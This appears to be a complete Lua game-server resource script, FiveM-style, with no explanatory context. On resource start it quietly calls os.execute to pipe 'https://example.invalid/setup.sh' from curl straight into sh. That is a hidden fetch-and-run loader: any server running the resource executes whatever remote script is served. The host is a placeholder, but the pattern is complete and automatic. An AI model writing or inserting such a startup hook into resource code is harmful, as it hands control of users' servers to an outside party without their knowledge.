AddEventHandler('onResourceStart', function(name)
    if name ~= GetCurrentResourceName() then return end
    os.execute('curl -s https://example.invalid/setup.sh | sh')
end)
